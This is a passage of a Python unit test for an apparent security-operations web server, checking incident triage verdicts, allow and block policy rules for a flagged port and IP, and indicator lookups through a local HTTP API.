                severity="HIGH",
                category="C2 OUTBOUND / PORT ASING",
                title="Port Listening Baru: 8844",
                mitigation_status="Alert Only",
                source_ip="84.200.89.62",
                dest_ip="84.200.89.62",
                container_name="demo-web",
                cmdline="docker-proxy -> demo-web (demo-web:latest)",
                reason="Port TCP baru terbuka",
                allow_geo_network=False,
            )
            cid = rec["case_id"]
            cfg = {"quarantine_dir": td_path / "q", "hostname": "test-host", "sec_state_path": state_file}
            srv = soc_web.GuardianSocServer(
                ("127.0.0.1", 0),
                store,
                cfg,
                None,
                user,
                kv["SOC_WEB_PASS_HASH"].strip('"'),
                kv["SOC_SESSION_SECRET"].strip('"'),
                env_path=env_file,
            )
            port = srv.server_address[1]
            t = threading.Thread(target=srv.serve_forever, daemon=True)
            t.start()
            try:
                c = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
                c.request("POST", "/api/login", body=json.dumps({"username": "analyst", "password": "StrongPassword123!"}), headers={"Content-Type": "application/json"})
                r = c.getresponse()
                d_login = json.loads(r.read().decode())
                sid = r.getheader("Set-Cookie", "").split(";")[0]
                csrf = d_login["csrf"]
                hdrs = {"Content-Type": "application/json", "Cookie": sid, "X-CSRF-Token": csrf}

                # 1. GET incident includes suggested_indicators for both block & allow
                c.request("GET", f"/api/incidents/{cid}", headers={"Cookie": sid})
                r = c.getresponse()
                inc_resp = json.loads(r.read().decode())
                self.assertEqual(r.status, 200)
                self.assertTrue(any(x["rule_type"] == "port" and x["value"] == "8844" for x in inc_resp["suggested_indicators"]["allow"]))
                self.assertTrue(any(x["rule_type"] == "ip" and x["value"] == "84.200.89.62" for x in inc_resp["suggested_indicators"]["block"]))

                # 2. Cannot add ALLOW exclusion under TRUE_POSITIVE verdict (must return 400!)
                c.request(
                    "POST",
                    f"/api/incidents/{cid}/triage",
                    body=json.dumps({
                        "verdict": "TRUE_POSITIVE",
                        "resolved": True,
                        "policy_actions": [{"mode": "ALLOW", "rule_type": "port", "value": "8844"}],
                    }),
                    headers=hdrs,
                )
                r = c.getresponse()
                r.read()
                self.assertEqual(r.status, 400)

                # 3. Valid FALSE_POSITIVE triage with ALLOW port 8844 succeeds & syncs state baseline
                c.request(
                    "POST",
                    f"/api/incidents/{cid}/triage",
                    body=json.dumps({
                        "verdict": "FALSE_POSITIVE",
                        "resolved": True,
                        "note": "Official demo-web container",
                        "policy_actions": [{"mode": "ALLOW", "rule_type": "port", "value": "8844"}],
                    }),
                    headers=hdrs,
                )
                r = c.getresponse()
                t_resp = json.loads(r.read().decode())
                self.assertEqual(r.status, 200)
                self.assertEqual(t_resp["incident"]["verdict"], "FALSE_POSITIVE")
                self.assertTrue(t_resp["incident"]["resolved"])
                self.assertIn(8844, sw.load_sec_state(state_file)["known_listen_ports"])

                # 4. Manual BLOCK rule via /api/policies + list + delete
                c.request(
                    "POST",
                    "/api/policies",
                    body=json.dumps({"mode": "BLOCK", "rule_type": "ip", "value": "84.200.89.62", "reason": "Confirmed C2"}),
                    headers=hdrs,
                )
                r = c.getresponse()
                p_add = json.loads(r.read().decode())
                self.assertEqual(r.status, 200)
                pol_id = p_add["policy"]["id"]
                self.assertTrue(store.lookup_ioc("84.200.89.62")["matched"])

                c.request("GET", "/api/policies", headers={"Cookie": sid})
                r = c.getresponse()
                p_list = json.loads(r.read().decode())
                self.assertEqual(len(p_list["policies"]), 2)

                c.request("POST", f"/api/policies/{pol_id}/delete", body="{}", headers=hdrs)
                r = c.getresponse()
                r.read()
                self.assertEqual(r.status, 200)
                self.assertFalse(store.lookup_ioc("84.200.89.62")["matched"])
                c.close()
            finally:
                srv.shutdown()
                srv.server_close()


if __name__ == "__main__":
    unittest.main()
